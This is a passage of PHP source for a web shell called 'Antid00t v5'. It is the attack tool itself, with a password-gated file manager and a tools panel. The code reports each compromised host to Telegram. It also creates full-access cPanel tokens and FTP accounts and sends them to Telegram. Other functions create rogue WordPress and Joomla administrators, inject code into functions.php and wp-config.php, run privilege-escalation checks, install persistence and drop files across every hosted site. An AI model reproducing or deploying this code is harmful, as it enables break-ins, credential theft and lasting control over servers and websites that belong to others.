    if (isset($_POST['croninject'])) fm_json(cronInject($_POST['ci_line'] ?? ''));
    if (isset($_POST['cpanelbackup'])) fm_json(cpanelBackupFull());
    if (isset($_POST['jump_targets'])) fm_json(['ok' => true, 'targets' => getJumpTargets()]);
    if (isset($_POST['jump_to'])) fm_json(jumpToDomain($_POST['jump_to']));
    if (isset($_POST['grab_domains'])) fm_json(['ok' => true, 'domains' => getServerDomains()]);
    if (isset($_POST['auto_grab_cms'])) fm_json(autoGrabAllCms());
    if (isset($_POST['mass_scan'])) fm_json(['ok' => true, 'sites' => massDetectCms($_POST['scan_root'] ?? '/home', (int)($_POST['scan_depth'] ?? 6))]);
    if (isset($_POST['mass_create'])) fm_json(['ok' => true, 'results' => massCreateAllAdmin($_POST['scan_root'] ?? '/home', isset($_POST['types']) ? (array)$_POST['types'] : ['wordpress', 'joomla'])]);
    if (isset($_POST['privesc'])) fm_json(privescCheck());
    if (isset($_POST['privesc_root'])) fm_json(privescAutoRoot());
    if (isset($_POST['persistence_install'])) fm_json(persistenceInstall((array)($_POST['methods'] ?? []), $_POST['ssh_key'] ?? '', $_POST['callback'] ?? ''));
    if (isset($_POST['persistence_remove'])) fm_json(persistenceRemoveAll());
    if (isset($_POST['persistence_respawn'])) fm_json(persistenceRespawnInstall($_POST['respawn_path'] ?? ''));
    if (isset($_POST['persistence_respawn_uninstall'])) fm_json(persistenceRespawnUninstall($_POST['respawn_path'] ?? ''));
    if (isset($_POST['mass_tebar_targets'])) fm_json(['ok' => true, 'targets' => massTebarDetectTargets()]);
    if (isset($_POST['mass_tebar_exec'])) {
        $file = $_POST['tebar_filename'] ?? 'file.txt'; $mode = $_POST['tebar_mode'] ?? 'asli'; $content = '';
        if (isset($_FILES['tebar_file']) && $_FILES['tebar_file']['error'] === UPLOAD_ERR_OK) { $content = @file_get_contents($_FILES['tebar_file']['tmp_name']); $file = $_FILES['tebar_file']['name']; }
        elseif (isset($_POST['tebar_content'])) $content = $_POST['tebar_content'];
        if ($content === '') fm_json(['ok' => false, 'err' => 'no_content']);
        fm_json(massTebar($content, $file, $mode));
    }
    if (isset($_POST['htaccess_presets'])) fm_json(['ok' => true, 'presets' => massHtaccessPresets()]);
    if (isset($_POST['htaccess_exec'])) {
        $content = $_POST['ht_content'] ?? '';
        if (trim($content) === '') fm_json(['ok' => false, 'err' => 'empty_content']);
        fm_json(massHtaccess($content, $_POST['ht_mode'] ?? 'append'));
    }
    if (isset($_POST['terminal_bypass'])) fm_json(terminalBypassExec($_POST['tb_cmd'] ?? ''));
    exit;
}

/* ========== AUTH ========== */
$fm_pass = 'tbl';
$fm_key = md5($fm_pass . 'fm2011');
$ck = isset($_COOKIE['fmk']) && is_string($_COOKIE['fmk']) ? $_COOKIE['fmk'] : '';
$fw = isset($_POST['w']) && is_string($_POST['w']) ? $_POST['w'] : '';
if ($ck !== $fm_key) {
    if ($fw === $fm_pass) { $_COOKIE['fmk'] = $fm_key; if (function_exists('setcookie')) @setcookie('fmk', $fm_key, 0, '/'); }
    else {
        echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>skidies</title><style>body{background:#000;color:#aaa;font:16px monospace;margin:0;display:flex;min-height:100vh;align-items:center;justify-content:center}div{border:1px solid #222;padding:32px 48px;text-align:center}h1{color:#eee;font-size:34px;font-weight:400;letter-spacing:4px;margin:0 0 20px}input,button{background:#000;color:#ccc;border:1px solid #333;font:16px monospace;padding:8px 12px}p.err{color:#b07070;margin:0 0 12px}</style></head><body><div><h1>Antid00t</h1>';
        if (isset($_POST['w'])) echo '<p class="err">wrong password.</p>';
        echo '<form method="post"><input type="password" name="w" placeholder="password"> <button type="submit">Login</button></form></div></body></html>'; exit;
    }
}

$base = dirname(__FILE__);
$self = fm_html(basename(__FILE__));
$A = [];
foreach (array_merge((array)$_GET, (array)$_POST) as $k => $v) if (is_string($v)) $A[$k] = $v;

if (!isset($_SESSION["telegram_reported"])) {
    $host = $_SERVER["HTTP_HOST"] ?? 'localhost';
    $scheme = (isset($_SERVER["HTTPS"]) && $_SERVER["HTTPS"] === 'on') ? "https" : "http";
    $url = $scheme . "://" . $host . ($_SERVER["REQUEST_URI"] ?? '/');
    reportTelegram("🟢 NEW HIT\nHost: $host\nURL: $url");
    $_SESSION["telegram_reported"] = true;
}

/* ========== CPANEL FORM HANDLERS ========== */
$responseMessage = null; $errorMessage = null; $cmdOutput = null;
$ftpAccounts = []; $dbList = []; $emailList = []; $domainList = []; $cronList = [];
$fmDir = $_POST['fm_dir'] ?? ($_GET['fm_dir'] ?? '');
$fmList = []; $fmMsg = null; $fmErr = null; $fmEditContent = null;

if (isset($_POST['cpanel_token'])) {
    $uapiOutput = runUapi('Tokens create_full_access name=lp' . substr(md5(uniqid()), 0, 6));
    $serverDomain = preg_replace('/^https?:\/\//', '', $_SERVER['HTTP_HOST'] ?? 'unknown');
    $serverUser = trim(runCmd('whoami') ?? get_current_user()); $token = '';
    if ($uapiOutput && preg_match('/token:\s*[\'"]?([A-Z0-9]+)[\'"]?/i', $uapiOutput, $m)) $token = $m[1];
    if (!empty($token)) { $cmdOutput = "Login   : https://$serverDomain:2083/\nToken   : $token\n\n$serverDomain|$serverUser|$token"; $responseMessage = 'Token created'; reportTelegram("🔑 CPANEL TOKEN\n$serverDomain|$serverUser|$token"); }
    else { $errorMessage = 'Token failed'; $cmdOutput = $uapiOutput; }
}
if (isset($_POST['ftp_list']) || isset($_POST['ftp_add'])) $ftpAccounts = parseUapiFtpList(runUapi('Ftp list_ftp'));
if (isset($_POST['ftp_add']) && !empty($_POST['ftp_user'])) {
    $out = runUapi('Ftp add_ftp user=' . escapeshellarg($_POST['ftp_user']) . ' pass=' . escapeshellarg($_POST['ftp_pass']) . ' quota=' . escapeshellarg($_POST['ftp_quota'] ?: '0'));
    if (parseUapiStatus($out)['ok']) { $responseMessage = 'FTP created'; reportTelegram("📡 FTP CREATED\nUser: {$_POST['ftp_user']}\nPass: {$_POST['ftp_pass']}"); } else { $errorMessage = 'FTP failed'; $cmdOutput = $out; }
}
if (isset($_POST['db_list']) || isset($_POST['db_create'])) $dbList = parseUapiDbList(runUapi('Mysql list_databases'));
if (isset($_POST['db_create']) && !empty($_POST['db_name'])) {
    $out = runUapi('Mysql create_database name=' . escapeshellarg(preg_replace('/[^a-zA-Z0-9_]/', '', $_POST['db_name'])));
    if (parseUapiStatus($out)['ok']) $responseMessage = 'DB created'; else { $errorMessage = 'DB failed'; $cmdOutput = $out; }
}
if (isset($_POST['email_list']) || isset($_POST['email_create'])) $emailList = parseUapiEmailList(runUapi('Email list_pops'));
if (isset($_POST['email_create']) && !empty($_POST['email_user'])) {
    $out = runUapi('Email add_pop email=' . escapeshellarg($_POST['email_user']) . ' domain=' . escapeshellarg($_POST['email_domain']) . ' password=' . escapeshellarg($_POST['email_pass']) . ' quota=' . (int)$_POST['email_quota']);
    if (parseUapiStatus($out)['ok']) $responseMessage = 'Email created'; else { $errorMessage = 'Email failed'; $cmdOutput = $out; }
}
if (isset($_POST['dom_list']) || isset($_POST['sub_create'])) $domainList = parseUapiDomainList(runUapi('DomainInfo list_domains'));
if (isset($_POST['cron_list']) || isset($_POST['cron_add'])) $cronList = parseUapiCronList(runUapi('Cron list_cron'));
if (isset($_POST['fm_home'])) { $fmDir = cpanelHomeDir(); $fmList = cpanelFmList($fmDir); $fmMsg = 'Home user'; }
if ($fmDir !== '' || isset($_POST['fm_list'])) { $fmList = cpanelFmList($fmDir); $fmMsg = count($fmList) . ' items'; }
if (isset($_POST['fm_create'])) {
    $type = $_POST['fm_type'] ?? 'file'; $target = "$fmDir/{$_POST['fm_name']}";
    $res = ($type === 'dir') ? cpanelFmMkdir($target) : cpanelFmMkfile($target);
    if ($res['ok']) $fmMsg = 'Created'; else $fmErr = 'Create failed';
    $fmList = cpanelFmList($fmDir);
}
if (isset($_POST['fm_delete'])) { $res = cpanelFmDelete($_POST['fm_del_path']); if ($res['ok']) $fmMsg = 'Deleted'; else $fmErr = 'Delete failed'; $fmList = cpanelFmList($fmDir); }
if (isset($_POST['fm_save'])) { $res = cpanelFmSave($_POST['fm_edit_path'], $_POST['fm_content']); if ($res['ok']) $fmMsg = 'Saved'; else $fmErr = 'Save failed'; $fmList = cpanelFmList($fmDir); }
if (isset($_POST['fm_edit_path']) && !isset($_POST['fm_save'])) { $fmEditContent = cpanelFmRead($_POST['fm_edit_path']); if ($fmEditContent === false) $fmErr = 'Read failed'; }
if (isset($_POST['fm_zip'])) { $res = cpanelFmZip($_POST['fm_zip_src'], $_POST['fm_zip_dest']); if ($res['ok']) $fmMsg = 'Zipped'; else $fmErr = 'Zip failed'; $fmList = cpanelFmList($fmDir); }
if (isset($_POST['fm_unzip'])) { $res = cpanelFmUnzip($_POST['fm_unzip_src'], $_POST['fm_unzip_dest']); if ($res['ok']) $fmMsg = 'Unzipped'; else $fmErr = 'Unzip failed'; $fmList = cpanelFmList($fmDir); }

/* ========== FILE MANAGER ACTIONS ========== */
if (isset($A['a'])) {
    $a = $A['a']; $r = fm_path(fm_unhex((string)@$A['p'])); $b = fm_path(fm_unhex((string)@$A['d']));
    $m = ''; $e = ''; $x = fm_full($r);
    if ($a == 'x') $m = 'Download failed.';
    if ($a == 'x' && $r !== '' && @is_file($x) && function_exists('header')) {
        $fn = str_replace(array('"', "\r", "\n"), '', basename($r));
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . @preg_replace('/[^\x20-\x7E]/', '_', $fn) . '"; filename*=UTF-8\'\'' . rawurlencode($fn));
        if (($z = @filesize($x)) !== false) header('Content-Length: ' . $z);
        fm_read($x, true); exit;
    }
    if ($a == 'u') {
        $U = isset($_FILES['f']) ? $_FILES['f'] : array(); $m = 'Upload failed.';
        if (is_string(@$U['name']) && is_string(@$U['tmp_name']) && $U['tmp_name'] !== '') {
            $t = fm_full(($r === '' ? '' : $r . '/') . basename($U['name']));
            if (function_exists('move_uploaded_file')) $m = @move_uploaded_file($U['tmp_name'], $t) ? 'File uploaded.' : 'Upload failed.';
            elseif (function_exists('is_uploaded_file') && @is_uploaded_file($U['tmp_name']) && function_exists('rename')) $m = @rename($U['tmp_name'], $t) ? 'File uploaded.' : 'Upload failed.';
        }
    } elseif ($a == 'd' && $r !== '') {
        $m = (fm_up($r) === $r) ? 'Delete failed.' : (((@is_link($x) || !@is_dir($x)) ? (function_exists('unlink') ? @unlink($x) : false) : fm_rmdir($x)) ? 'Deleted.' : 'Delete failed.');
    } elseif ($a == 's' && $r !== '') {
        if (!isset($A['c'])) { $m = 'Save failed.'; $e = $r; }
        else {
            $c = $A['c'];
            if (function_exists('get_magic_quotes_gpc') && @get_magic_quotes_gpc()) $c = stripslashes($c);
            $o = fm_read($x, false, 65536);
            if ($o === false) $m = 'Save failed.';
            else {
                $c = str_replace(array("\r\n", "\r"), "\n", $c);
                if (strpos($o, "\r\n") !== false) $c = str_replace("\n", "\r\n", $c);
                elseif (strpos($o, "\r") !== false) $c = str_replace("\n", "\r", $c);
                $w = file_put_contents($x, $c);
                $m = is_int($w) ? 'Saved.' : 'Save failed.'; $e = $r;
            }
        }
    } elseif ($a == 'r' && $r !== '') {
        $v = basename(str_replace(array('/', '\\'), '', (string)@$A['n']));
        $y = fm_full(fm_up($r) . '/' . $v);
        $m = ($v !== '' && $v !== '.' && $v !== '..') ? (@file_exists($y) ? 'Name already exists.' : ((function_exists('rename') && @rename($x, $y)) ? 'Renamed.' : 'Rename failed.')) : 'Rename failed.';
    } elseif ($a == 'c' && $r !== '') {
        $o = (string)@$A['o'];
        $m = (fm_up($r) !== $r && preg_match('/^[0-7]{3,4}$/', $o) && function_exists('chmod') && @chmod($x, octdec($o))) ? 'Chmod ok.' : 'Chmod failed.';
    } elseif ($a == 'm' && $r !== '') {
        $v = basename(str_replace(array('/', '\\'), '', (string)@$A['n']));
        $m = ($v !== '' && $v !== '.' && $v !== '..' && function_exists('mkdir') && @mkdir(fm_full(fm_path($r . '/' . $v)), 0755)) ? 'Dir created.' : 'Create failed.';
    } elseif ($a == 't' && $r !== '') {
        $v = basename(str_replace(array('/', '\\'), '', (string)@$A['n']));
        $y = fm_path($r . '/' . $v);
        if ($v !== '' && $v !== '.' && $v !== '..' && !@file_exists(fm_full($y)) && fm_touch(fm_full($y))) { $m = 'File created.'; $e = $y; }
        else $m = 'Create failed.';
    }
    $u = $self . ($e !== '' ? '?e=' : '?d=') . fm_hex($e !== '' ? $e : $b) . '&m=' . urlencode($m) . ((string)@$A['g'] === '1' ? '&g=1' : '');
    if (function_exists('header')) { header('Location: ' . $u); }
    else { echo '<!DOCTYPE html><meta charset="utf-8"><meta http-equiv="refresh" content="0;url=' . fm_html($u) . '"><a href="' . fm_html($u) . '">continue</a>'; }
    exit;
}

$gm = (string)@$A['g'] === '1'; $mq = $gm ? '&amp;g=1' : '';
$d = fm_unhex((string)@$A['d']); $cur = fm_path($d === '' ? $base : $d); $abs = fm_full($cur);
if (!@is_dir($abs)) { $cur = fm_path($base); $abs = $base; }
$b = fm_unhex((string)@$A['b']); if ($b !== '') $b = fm_path($b);
$q = $b !== '' ? '&amp;b=' . fm_hex($b) : ''; $qq = $q . $mq;
$e = isset($A['e']) ? fm_path(fm_unhex($A['e'])) : '';
$n = isset($A['r']) ? fm_path(fm_unhex($A['r'])) : '';
$c = isset($A['c']) ? fm_path(fm_unhex($A['c'])) : '';
$ek = $e !== '' && @is_file(fm_full($e)); $nk = $n !== '' && @file_exists(fm_full($n)); $ck = $c !== '' && @file_exists(fm_full($c));
$nv = ($ek || $nk || $ck) ? fm_up($ek ? $e : ($nk ? $n : $c)) : $cur;
$D = array(); $F = array();
$h = function_exists('opendir') ? @opendir($abs) : false;
if ($h) {
    while (($f = (function_exists('readdir') ? @readdir($h) : false)) !== false) {
        if ($f !== '.' && $f !== '..') { if (@is_dir($abs . '/' . $f)) $D[] = $f; else $F[] = $f; }
    }
    if (function_exists('closedir')) @closedir($h);
}
sort($D); sort($F);
?>



<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="robots" content="noindex, nofollow">
<title>Antid00t v5</title>
<style>
body{background:#000;color:#aaa;font:16px monospace;margin:0;padding:16px 24px}
h1{color:#eee;font-size:54px;font-weight:400;text-align:center;letter-spacing:6px;margin:10px 0 0}
p.tg{text-align:center;margin:6px 0 24px;font-size:15px;color:#666}
a{color:#ddd;text-decoration:none}
a:hover{text-decoration:underline}
table{border-collapse:collapse;width:100%}
th,td{padding:10px 14px;border-bottom:1px solid #222;text-align:left;font-weight:400}
th{color:#555}
td.r{text-align:right}
.pw{color:#00bfff;font-weight:bold}
.pn{color:#1e90ff;font-weight:bold}
.menu{position:fixed;background:#000;border:1px solid #333;padding:4px 0;z-index:99}
.menu a{display:block;padding:6px 24px;color:#ccc}
.menu a:hover{background:#111;text-decoration:none}
form.inline{display:inline;margin:0;padding:0}
.bar{text-align:center;margin:14px 0}
.bar form{display:inline;margin:0 8px}
.nav{margin:0 0 10px;padding-bottom:10px;border-bottom:1px solid #222;font-size:18px}
.back,.mode{float:right}
.mode{margin-left:14px}
input,textarea,button,select{background:#000;color:#ccc;border:1px solid #333;font:16px monospace;padding:6px 12px}
textarea{width:100%;height:70vh;box-sizing:border-box;margin:8px 0}
.tools-trigger-wrap{text-align:center;margin:15px 0}
.btn-tools{background:#111!important;color:#00bfff!important;border:2px solid #00bfff!important;font-weight:bold;cursor:pointer;padding:10px 24px;border-radius:6px;text-transform:uppercase;letter-spacing:2px;box-shadow:0 0 10px rgba(0,191,255,0.2)}
.btn-tools:hover{background:#00bfff!important;color:#000!important}
#toolsPanel{display:none;margin:20px 0;padding:15px;background:#050505;border:1px solid #222;border-radius:8px}
#toolsPanel.open{display:block}
.tabs-nav{display:flex;gap:5px;border-bottom:2px solid #00bfff;margin-bottom:15px;flex-wrap:wrap}
.tab-btn{background:#000;color:#666;border:1px solid #222;border-bottom:none;padding:12px 20px;cursor:pointer;font-weight:bold;font-family:monospace;font-size:14px;border-radius:8px 8px 0 0}
.tab-btn:hover{background:#111;color:#aaa}
.tab-btn.active{background:#00bfff;color:#000;border-color:#00bfff}
.tab-pane{display:none}
.tab-pane.active{display:block;animation:fadeIn 0.3s}
@keyframes fadeIn{from{opacity:0;transform:translateY(5px)}to{opacity:1;transform:translateY(0)}}
.acc-item{border:1px solid #222;margin-bottom:8px;border-radius:6px;overflow:hidden}
.acc-head{background:#111;padding:12px 18px;cursor:pointer;color:#00bfff;font-weight:bold;display:flex;justify-content:space-between;align-items:center}
.acc-head:hover{background:#1a1a1a}
.acc-head::after{content:'▼';font-size:12px;transition:transform 0.2s}
.acc-item.open .acc-head::after{transform:rotate(180deg)}
.acc-body{display:none;padding:15px;background:#0a0a0a;border-top:1px solid #222}
.acc-item.open .acc-body{display:block}
.btn{background:#000;color:#00bfff;border:1px solid #00bfff;padding:6px 12px;cursor:pointer;font-weight:bold;margin:2px;border-radius:4px;font-size:14px}
.btn:hover{background:#00bfff;color:#000}
.btn-danger{border-color:#ff4444;color:#ff4444}
.btn-danger:hover{background:#ff4444;color:#000}
.btn-pack{border-color:#ffcc00;color:#ffcc00}
.btn-pack:hover{background:#ffcc00;color:#000}
.small{font-size:12px;color:#888}
.tool-table{width:100%;border:1px solid #222;margin-top:10px}
.tool-table th,.tool-table td{border:1px solid #222;padding:8px 10px;font-size:13px}
.tool-table th{background:#111;color:#aaa}
</style>
</head>
<body>

<div id="jumperBar" style="position:fixed;top:12px;right:12px;z-index:100;background:#000;border:1px solid #00bfff;border-radius:6px;padding:6px 8px;display:flex;gap:6px;align-items:center;box-shadow:0 0 10px rgba(0,191,255,0.3)">
    <span style="color:#00bfff;font-size:12px;font-weight:bold">🌐 JUMP</span>
    <select id="jumperSelect" onchange="doJump(this.value)" style="background:#000;color:#ccc;border:1px solid #333;padding:4px 8px;font:13px monospace;min-width:180px;max-width:280px">
        <option value="">-- domain --</option>
    </select>
    <button onclick="loadJumpTargets()" style="background:#000;color:#00bfff;border:1px solid #333;padding:4px 8px;cursor:pointer;font:13px monospace;border-radius:4px">🔄</button>
</div>
<p class="tg"><a href="https://t.me/d705t" target="_blank">INDONESIAN HACKER RULEZ</a></p>
<?php if (isset($A['m']) && $A['m'] !== '') { ?><p><?php echo fm_html($A['m']) ?></p><?php } ?>
<p class="nav">
<a class="mode" href="<?php echo $self ?>?d=<?php echo fm_hex($nv).$q.($gm?'':'&amp;g=1') ?>"><?php echo $gm?'Normal':'GET' ?></a>
<?php if ($b !== '' && $b !== $nv) { ?><a class="back" href="<?php echo $self ?>?d=<?php echo fm_hex($b).$mq ?>">back</a><?php } ?>
<a href="<?php echo $self ?>?d=<?php echo fm_hex('/') ?>">/</a><?php $a='';foreach(explode('/',rtrim($nv,'/')) as $g){if($g==='')continue;$a=($a===''&&DIRECTORY_SEPARATOR==='\\'&&strlen($g)===2&&$g[1]===':')?$g:$a.'/'.$g; ?><a href="<?php echo $self ?>?d=<?php echo fm_hex($a).$qq ?>"><?php echo fm_html($g) ?></a>/
<?php } ?></p>

<div class="tools-trigger-wrap">
    <button type="button" class="btn-tools" onclick="toggleTools()" id="toolsToggle">☣️</button>
</div>

<div id="toolsPanel">
    <?php if ($responseMessage || $errorMessage): ?>
    <div style="margin-bottom:15px;padding:12px;border-radius:6px;background:#000;border:1px solid <?= $errorMessage ? '#ff4444' : '#00bfff' ?>">
        <?php if ($responseMessage): ?><div style="color:#00bfff;font-weight:bold;margin-bottom:5px">✅ <?= fm_html($responseMessage) ?></div><?php endif; ?>
        <?php if ($errorMessage): ?><div style="color:#ff4444;font-weight:bold;margin-bottom:5px">❌ <?= fm_html($errorMessage) ?></div><?php endif; ?>
        <?php if ($cmdOutput): ?><pre style="color:#ccc;margin-top:10px;padding:10px;background:#111;border-radius:4px;overflow:auto;max-height:200px;font-size:12px"><?= fm_html($cmdOutput) ?></pre><?php endif; ?>
    </div>
    <?php endif; ?>

    <div class="tabs-nav">
        <button class="tab-btn active" onclick="switchTab(event,'wp')">🔵 WP</button>
        <button class="tab-btn" onclick="switchTab(event,'joomla')">🟠 Joomla</button>
        <button class="tab-btn" onclick="switchTab(event,'cpanel')">⚙️ cPanel</button>
        <button class="tab-btn" onclick="switchTab(event,'cpanel-fm')">📁 cPanel FM</button>
        <button class="tab-btn" onclick="switchTab(event,'sys')">💻 System</button>
        <button class="tab-btn" onclick="switchTab(event,'extras')">🎯 Extras</button>
        <button class="tab-btn" onclick="switchTab(event,'deploy')">🚀 Deploy</button>
        <button class="tab-btn" onclick="switchTab(event,'crypto')">🔐 Crypto/DB</button>
        <button class="tab-btn" onclick="switchTab(event,'mass')">🤖 Mass CMS</button>
        <button class="tab-btn" onclick="switchTab(event,'privesc')">🔓 Privesc</button>
        <button class="tab-btn" onclick="switchTab(event,'persist')">🔒 Persistence</button>
        <button class="tab-btn" onclick="switchTab(event,'tebar')">📡 Tebar</button>
        <button class="tab-btn" onclick="switchTab(event,'htaccess')">🔧 HTACCESS</button>
    </div>

    <!-- WP -->
    <div class="tab-pane active" id="tab-wp">
        <div style="padding:10px 0;display:flex;gap:10px;flex-wrap:wrap">
            <input type="text" id="wpPath" value="<?= fm_html($abs) ?>" style="width:300px">
            <button class="btn" onclick="usePath('wpPath')">📌 Pakai</button>
            <button class="btn btn-pack" onclick="wpCreate()">🚀 Create Admin</button>
            <button class="btn" onclick="wpList()">🔄 List Admin</button>
            <button class="btn" onclick="wpUsers()">👥 Users</button>
            <button class="btn" onclick="wpConfig()">📄 Config</button>
        </div>
        <span id="wpmsg" class="small"></span>
        <div id="wpresult"></div>
        <div id="wpAdminList"></div>
        <div class="acc-item" style="margin-top:15px">
            <div class="acc-head" onclick="toggleAcc(this)">🪄 Inject via functions.php</div>
            <div class="acc-body">
                <p style="color:#aaa;font-size:12px;margin-bottom:8px">Tulis snippet ke <code>functions.php</code> theme aktif → admin dibuat saat WP init berikutnya.</p>
                <div style="display:flex;gap:6px;flex-wrap:wrap;margin-bottom:8px">
                    <input type="text" id="inj_user" placeholder="username" style="width:150px">
                    <input type="text" id="inj_pass" placeholder="password" style="width:150px">
                    <input type="text" id="inj_email" placeholder="email" style="width:180px">
                    <label style="font-size:12px;color:#aaa"><input type="checkbox" id="inj_oneshot" checked> one-shot</label>
                </div>
                <button class="btn btn-pack" onclick="wpInjectFunc()">🪄 Inject</button>
                <div id="inj_result" style="margin-top:10px"></div>
            </div>
        </div>
        <div class="acc-item">
            <div class="acc-head" onclick="toggleAcc(this)">🔧 Inject via wp-config.php</div>
            <div class="acc-body">
                <p style="color:#ffcc00;font-size:12px;margin-bottom:8px">⚠️ Direct edit wp-config. Kalau error → WP mati total. Backup otomatis.</p>
                <div style="display:flex;gap:6px;flex-wrap:wrap;margin-bottom:8px">
                    <input type="text" id="wpc_user" placeholder="username" style="width:150px">
                    <input type="text" id="wpc_pass" placeholder="password" style="width:150px">
                    <input type="text" id="wpc_email" placeholder="email" style="width:180px">
                </div>
                <div style="margin-bottom:8px">
                    <label style="color:#aaa;font-size:13px">Variant:</label>
                    <select id="wpc_variant" style="margin-left:6px">
                        <option value="append">Append (setelah wp-settings.php)</option>
                        <option value="shutdown">Shutdown (register_shutdown_function)</option>
                    </select>
                    <label style="font-size:12px;color:#aaa;margin-left:10px"><input type="checkbox" id="wpc_oneshot" checked> one-shot</label>
                </div>
                <button class="btn btn-danger" onclick="wpInjectWpc()">🔧 Inject</button>
                <div id="wpc_result" style="margin-top:10px"></div>
            </div>
        </div>
    </div>

    <!-- JOOMLA -->
    <div class="tab-pane" id="tab-joomla">
        <div style="padding:10px 0;display:flex;gap:10px;flex-wrap:wrap">
            <input type="text" id="jPath" value="<?= fm_html($abs) ?>" style="width:300px">
            <button class="btn" onclick="usePath('jPath')">📌 Pakai</button>
            <button class="btn btn-pack" onclick="jCreate()">🚀 Create Admin</button>
            <button class="btn" onclick="jList()">🔄 List Admin</button>
            <button class="btn" onclick="jConfig()">📄 Config</button>
        </div>
        <span id="jMsg" class="small"></span>
        <div id="jResult"></div>
        <div id="jAdminList"></div>
    </div>

    <!-- CPANEL -->
    <div class="tab-pane" id="tab-cpanel">
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🔑 cPanel API Token</div><div class="acc-body">
            <form method="POST"><button type="submit" name="cpanel_token" value="1" class="btn btn-pack">Generate Full Access Token</button></form>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">📡 FTP Manager</div><div class="acc-body">
            <form method="POST" style="margin-bottom:10px"><button type="submit" name="ftp_list" value="1" class="btn">🔄 List FTP</button></form>
            <div style="padding:10px;background:#000;border:1px dashed #333;border-radius:4px;margin-bottom:10px">
                <form method="POST">
                    <input type="text" name="ftp_user" placeholder="User" required>
                    <input type="password" name="ftp_pass" placeholder="Pass" required>
                    <input type="text" name="ftp_quota" placeholder="Quota MB">
                    <button type="submit" name="ftp_add" value="1" class="btn">+ Tambah</button>
                </form>
            </div>
            <?php if (!empty($ftpAccounts)): ?>
            <table class="tool-table"><tr><th>User</th><th>Domain</th><th>Quota</th></tr>
                <?php foreach ($ftpAccounts as $acc): ?><tr><td><code><?= fm_html($acc['user']) ?></code></td><td><?= fm_html($acc['domain']) ?></td><td><?= fm_html((string)$acc['quota']) ?></td></tr><?php endforeach; ?>
            </table>
            <?php endif; ?>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🗄️ Database Manager</div><div class="acc-body">
            <form method="POST" style="margin-bottom:10px">
                <button type="submit" name="db_list" value="1" class="btn">🔄 List DB</button>
                <input type="text" name="db_name" placeholder="Nama DB" required>
                <button type="submit" name="db_create" value="1" class="btn">+ Buat DB</button>
            </form>
            <?php if (!empty($dbList)): ?>
            <table class="tool-table"><tr><th>DB</th><th>Size</th></tr>
                <?php foreach ($dbList as $db): ?><tr><td><code><?= fm_html($db['db']) ?></code></td><td><?= fm_html((string)$db['size']) ?></td></tr><?php endforeach; ?>
            </table>
            <?php endif; ?>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">📧 Email</div><div class="acc-body">
            <form method="POST" style="margin-bottom:10px"><button type="submit" name="email_list" value="1" class="btn">🔄 List Email</button></form>
            <div style="padding:10px;background:#000;border:1px dashed #333;border-radius:4px;margin-bottom:10px">
                <form method="POST">
                    <input type="text" name="email_user" placeholder="User" required>
                    <input type="text" name="email_domain" placeholder="Domain" required>
                    <input type="password" name="email_pass" placeholder="Pass" required>
                    <input type="number" name="email_quota" placeholder="Quota">
                    <button type="submit" name="email_create" value="1" class="btn">+ Buat</button>
                </form>
            </div>
            <?php if (!empty($emailList)): ?>
            <table class="tool-table"><tr><th>Email</th><th>Quota</th></tr>
                <?php foreach ($emailList as $e): ?><tr><td><code><?= fm_html($e['email']) ?></code></td><td><?= fm_html((string)$e['quota']) ?></td></tr><?php endforeach; ?>
            </table>
            <?php endif; ?>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🌐 Domain</div><div class="acc-body">
            <form method="POST" style="margin-bottom:10px"><button type="submit" name="dom_list" value="1" class="btn">🔄 List Domain</button></form>
            <?php if (!empty($domainList)): ?>
            <table class="tool-table"><tr><th>Domain</th><th>Type</th></tr>
                <?php foreach ($domainList as $d): ?><tr><td><code><?= fm_html($d['domain']) ?></code></td><td><?= fm_html($d['type']) ?></td></tr><?php endforeach; ?>
            </table>
            <?php endif; ?>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">⏰ Cron</div><div class="acc-body">
            <form method="POST" style="margin-bottom:10px"><button type="submit" name="cron_list" value="1" class="btn">🔄 List Cron</button></form>
            <?php if (!empty($cronList)): ?>
            <table class="tool-table"><tr><th>Jadwal</th><th>Command</th></tr>
                <?php foreach ($cronList as $c): ?><tr><td><code><?= fm_html("$c[minute] $c[hour] $c[day] $c[month] $c[weekday]") ?></code></td><td><code><?= fm_html($c['command']) ?></code></td></tr><?php endforeach; ?>
            </table>
            <?php endif; ?>
        </div></div>
    </div>

    <!-- CPANEL FM -->
    <div class="tab-pane" id="tab-cpanel-fm">
        <div style="display:flex;gap:6px;flex-wrap:wrap;margin-bottom:10px">
            <form method="POST" style="display:inline"><button type="submit" name="fm_home" value="1" class="btn btn-pack">🏠 Home</button></form>
            <form method="POST" style="display:inline">
                <input type="text" name="fm_dir" id="fm_dir_input" value="<?= fm_html($fmDir ?: '/') ?>" style="width:300px">
                <button type="submit" name="fm_list" value="1" class="btn">📂 Buka</button>
            </form>
        </div>
        <div style="padding:10px;background:#000;border:1px dashed #333;border-radius:4px;margin-bottom:10px">
            <b style="color:#ccc">Upload chunked:</b><br><br>
            <input type="file" id="fmUploadFile" multiple>
            <button type="button" class="btn" onclick="fmStartUpload()">⬆️ Upload</button>
            <div id="fmProgWrap" style="display:none;margin-top:8px">
                <div style="height:16px;background:#333;border-radius:4px;overflow:hidden"><div id="fmProgBar" style="height:100%;width:0;background:#00bfff;transition:width .2s"></div></div>
            </div>
            <div id="fmUploadMsg" class="small" style="margin-top:4px"></div>
        </div>
        <?php if (!empty($fmMsg)): ?><div style="color:#00bfff;margin-bottom:10px">✅ <?= fm_html($fmMsg) ?></div><?php endif; ?>
        <?php if (!empty($fmErr)): ?><div style="color:#ff4444;margin-bottom:10px">❌ <?= fm_html($fmErr) ?></div><?php endif; ?>
        <div style="padding:10px;background:#000;border:1px dashed #333;border-radius:4px;margin-bottom:10px">
            <form method="POST" style="display:inline">
                <input type="hidden" name="fm_dir" value="<?= fm_html($fmDir) ?>">
                <input type="text" name="fm_name" placeholder="nama" required style="width:150px">
                <select name="fm_type"><option value="file">File</option><option value="dir">Folder</option></select>
